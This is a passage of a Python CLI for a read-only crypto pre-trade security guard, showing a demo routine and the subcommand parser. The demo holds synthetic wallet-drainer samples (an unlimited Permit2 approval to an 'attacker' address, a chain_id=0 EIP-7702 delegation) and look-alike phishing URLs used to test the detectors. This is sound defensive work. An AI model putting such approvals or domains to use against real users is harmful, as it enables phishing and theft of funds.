                spot = None
                print(f"  (spot unavailable: {e})")
            ro = oracle.check_feed(feed, spot=spot)
            print(fmt_oracle(ro)); print()
            summary[f"oracle_{feed}"] = ro.to_dict()
        except Exception as e:
            print(f"  live oracle check {feed} failed: {e}")
            summary[f"oracle_{feed}_error"] = str(e)

    print("--- 3) Synthetic security checks ---")
    now = int(time.time())
    attacker = "0x" + "a7" * 20
    victim = "0x" + "11" * 20
    cases_7702 = [
        ("7702 chain_id=0 + unknown delegate", {"chainId": 0, "address": attacker, "nonce": 0, "signer": victim, "submitter": attacker}),
        ("7702 revoke to 0x0 on chain 1", {"chainId": 1, "address": security.ZERO_ADDRESS, "nonce": 3, "signer": victim, "submitter": victim}),
    ]
    for label, p in cases_7702:
        r = security.check_eip7702(p)
        print(f"* {label}"); print(fmt_scan(r)); print()
        summary[label] = r.to_dict()
    slot = security.decode_delegation_code("0xef0100" + attacker[2:])
    print(f"* decode code slot 0xef0100||delegate -> {slot}")
    print(f"* decode revoke slot 0x -> {security.decode_delegation_code('0x')}")
    summary["code_slot_decode"] = slot
    print()

    permit2_bad = {
        "domain": {"name": "Permit2", "chainId": 1, "verifyingContract": "0x000000000022D473030F116dDEE9F6B43aC78BA3"},
        "primaryType": "PermitSingle",
        "message": {"details": {"token": "0x" + "22" * 20, "amount": str(security.UINT160_MAX),
                                "expiration": str(now + 365 * 86400), "nonce": 0},
                    "spender": attacker, "sigDeadline": str(now + 30 * 86400)},
    }
    permit_ok = {
        "domain": {"name": "USD Coin", "version": "2", "chainId": 1, "verifyingContract": "0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48"},
        "primaryType": "Permit",
        "message": {"owner": victim, "spender": "0x000000000022D473030F116dDEE9F6B43aC78BA3",
                    "value": "250000000", "nonce": 0, "deadline": now + 1200},
    }
    permit_nodomain = {"domain": {"name": "Token"}, "primaryType": "Permit",
                       "message": {"spender": "0x000000000022D473030F116dDEE9F6B43aC78BA3", "value": "1000", "deadline": now + 600}}
    for label, p in (("Permit2 unlimited + unknown spender + 1y expiration", permit2_bad),
                     ("EIP-2612 permit limited + allowlisted spender", permit_ok),
                     ("Permit missing domain chainId/verifyingContract", permit_nodomain)):
        r = security.check_permit(p, now=now)
        print(f"* {label}"); print(fmt_scan(r)); print()
        summary[label] = r.to_dict()

    for u in ("https://xn--metamask-9za.io/claim", "http://192.168.10.5/wallet-connect",
              "https://uniswap.org.airdrop-claim.xyz/", "https://app.uniswap.org/"):
        r = security.scan_url(u)
        print(f"* URL {u}"); print(fmt_scan(r)); print()
        summary[f"url {u}"] = r.to_dict()

    with tempfile.TemporaryDirectory(prefix="pretrade-guard-demo-") as tmp:
        lure = make_dummy_lure_repo(tmp)
        for d in (lure, os.path.join(tmp, "clean-research-notes")):
            r = security.scan_repo(d)
            print(f"* repo {os.path.basename(d)}"); print(fmt_scan(r)); print()
            summary[f"repo {os.path.basename(d)}"] = r.to_dict()
    print("(dummy lure repo temp dir cleaned up)")

    print("\n--- Summary verdicts ---")
    for k, v in summary.items():
        if isinstance(v, dict) and "verdict" in v:
            print(f"  {ICON[v['verdict']]}  {k}")
    if a.json_out:
        with open(a.json_out, "w") as fh:
            json.dump(summary, fh, indent=2, default=str)
        print(f"\nfull demo JSON written to {a.json_out}")
    return 0


def build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(prog="guard.py", description="Pre-Trade Execution & Security Guard (read-only)")
    sub = p.add_subparsers(dest="cmd", required=True)

    e = sub.add_parser("execution", help="audit live Kraken order book execution")
    e.add_argument("--pair", default="ETHUSD")
    e.add_argument("--side", choices=["buy", "sell"], default="buy")
    e.add_argument("--usd", type=float, default=10_000)
    e.add_argument("--warn-spread", type=float, default=10.0)
    e.add_argument("--block-spread", type=float, default=50.0)
    e.add_argument("--warn-slippage", type=float, default=15.0)
    e.add_argument("--block-slippage", type=float, default=75.0)
    e.add_argument("--json", action="store_true")
    e.set_defaults(func=cmd_execution)

    o = sub.add_parser("oracle", help="check live Chainlink feed freshness/sanity")
    o.add_argument("--feed", default="ETH/USD")
    o.add_argument("--spot", type=float, default=None, help="optional spot price to compare")
    o.add_argument("--live-spot", action="store_true", help="use live Kraken mid as spot")
    o.add_argument("--rpc", default=oracle.DEFAULT_RPC)
    o.add_argument("--warn-divergence", type=float, default=50.0)
    o.add_argument("--block-divergence", type=float, default=200.0)
    o.add_argument("--json", action="store_true")
    o.set_defaults(func=cmd_oracle)

    s = sub.add_parser("check-7702", help="static EIP-7702 authorization / code-slot check")
    s.add_argument("--file", required=True)
    s.add_argument("--allow-delegate", action="append")
    s.add_argument("--chain-id", type=int, default=None)
    s.add_argument("--json", action="store_true")
    s.set_defaults(func=cmd_7702)

    q = sub.add_parser("check-permit", help="static EIP-712 Permit / Permit2 check")
    q.add_argument("--file", required=True)
    q.add_argument("--allow-spender", action="append")
    q.add_argument("--max-deadline", type=int, default=3600)
    q.add_argument("--json", action="store_true")
    q.set_defaults(func=cmd_permit)

    u = sub.add_parser("scan-url", help="static URL risk scan")
    u.add_argument("--teach", action="store_true", help="v1.6: add a plain-English lesson for each finding")
    u.add_argument("url")
    u.add_argument("--json", action="store_true")
    u.set_defaults(func=cmd_url)

    d = sub.add_parser("scan-repo", help="static local repo-lure scan (never executes files)")
    d.add_argument("dir")
    d.add_argument("--exclude-tests", action="store_true",
                   help="skip test dirs/files (tests/, test/, __tests__/, test_*.py, *.test.js, ...); default: scan everything")
    d.add_argument("--json", action="store_true")
    d.set_defaults(func=cmd_repo)

    # ---- PTESG v1.2: paper trading (100% simulated; ledger is a local SQLite file) ----
    pp = sub.add_parser("paper", help="paper trading / simulated execution / risk journal (no real orders, ever)")
    ps = pp.add_subparsers(dest="paper_cmd", required=True)
    common = argparse.ArgumentParser(add_help=False)
    common.add_argument("--ledger", default=None, help=f"ledger path (default {paper.DEFAULT_LEDGER})")
    common.add_argument("--json", action="store_true")

    def cfg(x, defaults: bool):
        d = (lambda v: v) if defaults else (lambda v: None)
        x.add_argument("--cash", type=float, default=d(paper.DEFAULT_START_CASH), help="starting USD cash")
        x.add_argument("--fee-bps", type=float, default=d(paper.DEFAULT_FEE_BPS), help="taker fee in bps")
        x.add_argument("--max-position-pct", type=float, default=d(paper.DEFAULT_MAX_POSITION_PCT),
                       help="max single-position share of total equity (%%)")
        x.add_argument("--max-order-usd", type=float, default=d(paper.DEFAULT_MAX_ORDER_USD), help="max single-order USD")

    x = ps.add_parser("init", parents=[common], help="create a paper account")
    cfg(x, True)
    x.set_defaults(func=cmd_paper_init)
    x = ps.add_parser("reset", parents=[common], help="wipe the ledger and start over (unspecified settings are kept)")
    cfg(x, False)
    x.set_defaults(func=cmd_paper_reset)
    x = ps.add_parser("buy", parents=[common], help="guard-gated simulated buy at order-book VWAP")
    x.add_argument("pair")
    x.add_argument("amount", type=float, help="USD notional to spend")
    x.add_argument("--allow-warn", action="store_true", help="accept a WARN verdict (logged as allowed_warn)")
    x.set_defaults(func=cmd_paper_buy)
    x = ps.add_parser("sell", parents=[common], help="guard-gated simulated sell at order-book VWAP")
    x.add_argument("pair")
    x.add_argument("amount", type=float, nargs="?", default=None, help="USD proceeds (or base units with --base)")
    x.add_argument("--base", action="store_true", help="AMOUNT is in base-asset units")
    x.add_argument("--all", action="store_true", help="sell the entire position")
    x.add_argument("--allow-warn", action="store_true", help="accept a WARN verdict (logged as allowed_warn)")
    x.set_defaults(func=cmd_paper_sell)
    x = ps.add_parser("status", parents=[common], help="mark-to-market portfolio status and risk metrics")
    x.add_argument("--no-snapshot", action="store_true", help="do not record an equity snapshot")
    x.set_defaults(func=cmd_paper_status)
    x = ps.add_parser("history", parents=[common], help="audit journal of fills and blocked/rejected attempts")
    x.add_argument("--limit", type=int, default=20)
    x.add_argument("--all", action="store_true", help="no limit")
    x.add_argument("--blocked-only", action="store_true", help="only BLOCKED/REJECTED attempts")
    x.set_defaults(func=cmd_paper_history)

    # ---- PTESG v1.3: deterministic strategy backtester (public Kraken OHLC reads or a local file) ----
    b = sub.add_parser("backtest", help="look-ahead-free strategy backtest vs buy-and-hold (no real orders, ever)")
    b.add_argument("--pair", default="BTCUSD")
    b.add_argument("--strategy", choices=[*backtest.STRATEGY_NAMES, "all"], default="all")
    b.add_argument("--interval", type=int, default=60, help="candle minutes: " + ", ".join(map(str, backtest.VALID_INTERVALS)))
    b.add_argument("--file", default=None, help="offline CSV/JSON candles instead of fetching from Kraken")
    b.add_argument("--since", type=int, default=None, help="Kraken OHLC 'since' (unix seconds)")
    b.add_argument("--cash", type=float, default=backtest.DEFAULT_START_CASH, help="starting USD cash")
    b.add_argument("--fee-bps", type=float, default=backtest.DEFAULT_FEE_BPS, help="fee per side in bps")
    b.add_argument("--slippage-bps", type=float, default=backtest.DEFAULT_SLIPPAGE_BPS, help="adverse fill slippage in bps")
    b.add_argument("--max-position-pct", type=float, default=backtest.DEFAULT_MAX_POSITION_PCT,
                   help="max position share of equity (%%)")
    b.add_argument("--max-drawdown-pct", type=float, default=backtest.DEFAULT_MAX_DRAWDOWN_PCT,
                   help="circuit-breaker drawdown (%%); 0 disables")
    b.add_argument("--ema-fast", type=int, default=12)
    b.add_argument("--ema-slow", type=int, default=26)
    b.add_argument("--rsi-period", type=int, default=14)
    b.add_argument("--oversold", type=float, default=30.0)
    b.add_argument("--overbought", type=float, default=70.0)
    b.add_argument("--dca-every", type=int, default=24, help="DCA: buy every N bars")
    b.add_argument("--dca-usd", type=float, default=None, help="DCA: USD per buy (default 1%% of --cash)")
    b.add_argument("--json", action="store_true")
    b.set_defaults(func=cmd_backtest)

    # ---- PTESG v1.4: read-only token/pool risk, static calldata decoding, local web UI ----
    t = sub.add_parser("token-risk", help="read-only token/pool risk (DexScreener + GoPlus public APIs, or --file)")
    t.add_argument("--address", default=None, help="token contract / mint address")
    t.add_argument("--chain", default=None, help="one of: " + ", ".join(defi_risk.CHAINS) + " (default ethereum)")
    t.add_argument("--file", default=None, help="offline JSON fixture {dexscreener, goplus} (zero network)")
    t.add_argument("--timeout", type=float, default=defi_risk.DEFAULT_TIMEOUT)
    t.add_argument("--json", action="store_true")
    t.set_defaults(func=cmd_token_risk)

    cd = sub.add_parser("scan-calldata", help="static transaction calldata check (approve / permit / setApprovalForAll ...)")
    cd.add_argument("calldata", help="0x-prefixed hex calldata")
    cd.add_argument("--to", default=None, help="optional target contract address")
    cd.add_argument("--allow-spender", action="append")
    cd.add_argument("--json", action="store_true")
    cd.set_defaults(func=cmd_calldata)

    ck = sub.add_parser("check", help="v1.5 universal one-paste check: URL / token address / explorer link / hex calldata")
    ck.add_argument("input", help="a URL, token address (0x... or Solana), explorer/DexScreener token link, or 0x hex calldata")
    ck.add_argument("--chain", default="ethereum", help="chain for bare 0x token addresses: " + ", ".join(defi_risk.CHAINS))
    ck.add_argument("--file", default=None, help="offline token fixture {dexscreener, goplus} (zero network)")
    ck.add_argument("--timeout", type=float, default=defi_risk.DEFAULT_TIMEOUT)
    ck.add_argument("--json", action="store_true")
    ck.add_argument("--card", action="store_true", help="print only the shareable Risk Card text")
    ck.add_argument("--teach", action="store_true", help="v1.6: add a plain-English lesson for each finding")
    ck.set_defaults(func=cmd_check)

    # ---- PTESG v1.6: Sentinel (static; nothing is fetched) ----
    sm = sub.add_parser("scan-message", help="v1.6 scam-DM / post analyzer: social engineering + agent injection + links + identity")
    sm.add_argument("text", nargs="?", default=None, help="message text ('-' or omit to read stdin)")
    sm.add_argument("--file", default=None, help="read the message from a text file")
    sm.add_argument("--display-name", default=None)
    sm.add_argument("--handle", default=None)
    sm.add_argument("--staff", default=None, help="comma-separated staff names to detect look-alike impersonators")
    sm.add_argument("--teach", action="store_true", help="explain each finding in plain English")
    sm.add_argument("--post", action="store_true", help="print an anonymised community teaching post")
    sm.add_argument("--json", action="store_true")
    sm.set_defaults(func=cmd_scan_message)

    sp = sub.add_parser("scan-prompt", help="v1.6 detect prompt injection aimed at AI agents (hidden / encoded / role-spoof / fetch traps)")
    sp.add_argument("text", nargs="?", default=None, help="text ('-' or omit to read stdin)")
    sp.add_argument("--file", default=None)
    sp.add_argument("--teach", action="store_true")
    sp.add_argument("--json", action="store_true")
    sp.set_defaults(func=cmd_scan_prompt)

    ci = sub.add_parser("check-identity", help="v1.6 display name vs handle, staff/brand claims, homoglyph and staff look-alikes")
    ci.add_argument("--display-name", default=None)
    ci.add_argument("--handle", default=None)
    ci.add_argument("--staff", default=None, help="comma-separated real staff names")
    ci.add_argument("--teach", action="store_true")
    ci.add_argument("--json", action="store_true")
    ci.set_defaults(func=cmd_check_identity)

    ag = sub.add_parser("agent-gate", help="v1.6 pre-fetch gate for AI agents: ALLOW / HUMAN_REVIEW / DENY (URL is never fetched)")
    ag.add_argument("url")
    ag.add_argument("--context", default=None, help="the text that asked the agent to fetch the URL")
    ag.add_argument("--context-file", default=None)
    ag.add_argument("--allow-domain", action="append", help="agent allowlist (repeatable or comma-separated)")
    ag.add_argument("--source", choices=["untrusted", "owner"], default="untrusted", help="who asked for the fetch")
    ag.add_argument("--strict", action="store_true", help="turn HUMAN_REVIEW into DENY")
    ag.add_argument("--teach", action="store_true")
    ag.add_argument("--json", action="store_true")
    ag.set_defaults(func=cmd_agent_gate)

    # ---- PTESG v1.7 (offline / dry-run only) ----
    sel = sub.add_parser("selectors", help="v1.7 list every calldata selector the decoder covers")
    sel.add_argument("--json", action="store_true")
    sel.set_defaults(func=cmd_selectors)

    sg = sub.add_parser("swap-guard", help="v1.7 amountOutMin / sandwich guard (pure math, offline)")
    sg.add_argument("--expected-out", required=True)
    sg.add_argument("--min-out", required=True)
    sg.add_argument("--max-slippage-bps", type=int, default=50)
    sg.add_argument("--reserve-in", default=None)
    sg.add_argument("--reserve-out", default=None)
    sg.add_argument("--amount-in", default=None)
    sg.add_argument("--frontrun-in", default=None)
    sg.add_argument("--json", action="store_true")
    sg.set_defaults(func=cmd_swap_guard)

    hv = sub.add_parser("hard-veto", help="v1.7 deterministic-first gate: hard failures veto, anomaly scores are never averaged in")
    hv.add_argument("--hard-fail", action="append", default=[], help="a failed hard invariant, e.g. honeypot (repeatable)")
    hv.add_argument("--anomaly-score", type=float, default=0.0)
    hv.add_argument("--threshold", type=float, default=0.65)
    hv.add_argument("--benign-score", type=float, action="append", default=[])
    hv.add_argument("--json", action="store_true")
    hv.set_defaults(func=cmd_hard_veto)

    sq = sub.add_parser("sequencer-guard", help="v1.7 L2 sequencer-uptime + grace-period check (offline inputs)")
    sq.add_argument("--answer", required=True, help="0 = up, 1 = down")
    sq.add_argument("--started-at", required=True)
    sq.add_argument("--now", default=None)
    sq.add_argument("--grace", type=int, default=3600)
    sq.add_argument("--json", action="store_true")
    sq.set_defaults(func=cmd_sequencer_guard)

    tw = sub.add_parser("twap-guard", help="v1.7 TWAP window / multi-block manipulation check (offline)")
    tw.add_argument("--window-blocks", required=True)
    tw.add_argument("--manipulated-blocks", default=0)
    tw.add_argument("--base-price", type=float, default=None)
    tw.add_argument("--manipulated-price", type=float, default=None)
    tw.add_argument("--min-window", type=int, default=10)
    tw.add_argument("--json", action="store_true")
    tw.set_defaults(func=cmd_twap_guard)

    lc = sub.add_parser("lint-contract", help="v1.7 static Solidity lint (anti-simulation, sig loops, unchecked ecrecover, ...; not an audit)")
    lc.add_argument("--file", required=True)
    lc.add_argument("--json", action="store_true")
    lc.set_defaults(func=cmd_lint_contract)

    ti = sub.add_parser("check-token-identity", help="v1.7 is this the canonical token for that symbol (copycat / homoglyph check, offline)")
    ti.add_argument("--symbol", required=True)
    ti.add_argument("--address", required=True)
    ti.add_argument("--chain", default="ethereum")
    ti.add_argument("--registry", default=None, help="JSON {chain: {SYMBOL: address}} to extend the built-in list")
    ti.add_argument("--json", action="store_true")
    ti.set_defaults(func=cmd_token_identity)

    tg = sub.add_parser("trade-gate", help="v1.7 DRY-RUN rules gate for a trade plan (never executes; needs a human for any next step)")
    tg.add_argument("--file", required=True, help="trade plan JSON")
    tg.add_argument("--policy", default=None, help="optional policy override JSON")
    tg.add_argument("--json", action="store_true")
    tg.set_defaults(func=cmd_trade_gate)

    ic = sub.add_parser("check-intent", help="v1.7 compare a Permit/Permit2 request with a site's declared-intent manifest")
    ic.add_argument("--manifest", required=True)
    ic.add_argument("--file", required=True, help="typed-data JSON")
    ic.add_argument("--origin", default=None, help="the site host the request came from")
    ic.add_argument("--now", type=int, default=None, help="unix time to judge deadlines against (default: now; set for reproducible tests)")
    ic.add_argument("--json", action="store_true")
    ic.set_defaults(func=cmd_check_intent)

    sb = sub.add_parser("storyboard", help="v1.7 turn a scan result into a narrated beat list (text only; renders no media)")
    sb.add_argument("--file", default=None, help="a PTESG --json scan result")
    sb.add_argument("--url", default=None)
    sb.add_argument("--calldata", default=None)
    sb.add_argument("--title", default=None)
    sb.add_argument("--json", action="store_true")
    sb.set_defaults(func=cmd_storyboard)

    ck2 = sub.add_parser("card-key", help="v1.7 create a random card-signing key file (mode 600; key never printed)")
    ck2.add_argument("--out", required=True)
    ck2.add_argument("--json", action="store_true")
    ck2.set_defaults(func=cmd_card_key)

    sc = sub.add_parser("sign-card", help="v1.7 HMAC-sign a scan result (key from PTESG_CARD_KEY or --key-file)")
    sc.add_argument("--file", required=True, help="scan result JSON (from a --json run)")
    sc.add_argument("--input", default=None, help="the original scanned input, if the result lacks normalized_input")
    sc.add_argument("--key-file", default=None)
    sc.set_defaults(func=cmd_sign_card)

    vc = sub.add_parser("verify-card", help="v1.7 verify a signed card (exit 2 if invalid)")
    vc.add_argument("--card", required=True)
    vc.add_argument("--input", default=None, help="the input you are looking at; must match the card")
    vc.add_argument("--max-age", type=int, default=None, help="reject cards older than this many seconds")
    vc.add_argument("--key-file", default=None)
    vc.add_argument("--json", action="store_true")
    vc.set_defaults(func=cmd_verify_card)

    bt = sub.add_parser("check-batch", help="v1.7 scan up to 25 items (one per line); tokens are not fetched unless --online")
    bt.add_argument("--file", default="-", help="file with one item per line ('-' = stdin)")
    bt.add_argument("--chain", default="ethereum")
    bt.add_argument("--online", action="store_true", help="allow the read-only token lookups")
    bt.add_argument("--json", action="store_true")
    bt.set_defaults(func=cmd_batch)

    wt = sub.add_parser("watch", help="v1.7 local watchlist: add / remove / list / check (alerts are local only)")
    wt.add_argument("action", choices=["add", "remove", "list", "check"])
    wt.add_argument("item", nargs="?", default=None)
    wt.add_argument("--file", default=None, help="watchlist file (default ~/.ptesg/watchlist.json)")
    wt.add_argument("--chain", default="ethereum")
    wt.add_argument("--online", action="store_true")
    wt.add_argument("--alert-file", default=None, help="append alert lines to this local file")
    wt.add_argument("--json", action="store_true")
    wt.set_defaults(func=cmd_watch)

    da = sub.add_parser("domain-age", help="v1.7 WARN-only domain-age signal from a registration date YOU supply (no lookup)")
    da.add_argument("--url", required=True)
    da.add_argument("--age-days", type=int, default=None)
    da.add_argument("--registered", default=None, help="YYYY-MM-DD")
    da.add_argument("--today", default=None, help="YYYY-MM-DD (testing)")
    da.add_argument("--json", action="store_true")
    da.set_defaults(func=cmd_domain_age)

    rt = sub.add_parser("redteam", help="v1.7 offline red-team regression harness (hostile inputs must not PASS)")
    rt.add_argument("--json", action="store_true")
    rt.set_defaults(func=cmd_redteam)

    w = sub.add_parser("serve", help="hardened local web UI + JSON API (public read-only safety layer only)")
    w.add_argument("--host", default="127.0.0.1")
    w.add_argument("--port", type=int, default=8787)
    w.add_argument("--rate-limit", type=int, default=60, help="requests per minute per client IP")
    w.add_argument("--allow-remote", action="store_true", help="permit binding a non-loopback host (not recommended)")
    w.set_defaults(func=cmd_serve)

    m = sub.add_parser("demo", help="end-to-end demo")
    m.add_argument("--json-out", default=None)
    m.set_defaults(func=cmd_demo)
    return p


def main(argv=None) -> int:
    a = build_parser().parse_args(argv)
    try:
        return a.func(a)
    except (RuntimeError, ValueError, OSError) as e:
        print(f"error: {e}", file=sys.stderr)
        return 1


if __name__ == "__main__":
    sys.exit(main())
